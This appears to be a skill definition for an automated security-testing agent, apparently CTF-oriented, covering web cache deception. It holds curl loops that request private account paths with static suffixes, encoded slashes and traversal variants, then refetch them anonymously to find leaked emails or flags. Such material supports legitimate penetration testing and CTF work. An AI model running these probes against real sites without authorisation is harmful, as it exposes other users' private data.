---
id: gap-web-cache-deception
name: Web cache deception
description: Test path normalization and cache keys for private-data disclosure.
category: web
triggers: [cache deception, cache poisoning, path normalization]
tools: [curl, grep]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 82
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [web-category-overview, challenge-ore-1d870b]
references: [skill:web-category-overview, skill:challenge-ore-1d870b]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# Cache deception

## Steps

### 1. Request private paths with static suffixes

```bash
for path in "/account/profile.css" "/account/profile%2fcss" "/account/profile;.css" "/admin/..%2fprofile.css"; do
  echo "== $path"
  curl -sS -D - --max-time 10 "{target}{path}" 2>/dev/null | grep -aiE 'cache-control|x-cache|set-cookie|flag\{' | head -8
done
```

### 2. Re-request anonymously

```bash
curl -sS --max-time 10 "{target}/account/profile.css" 2>/dev/null | grep -aiE 'email|flag\{' | head -10
```

## Expected

A cached authenticated response or private data served to an anonymous user.
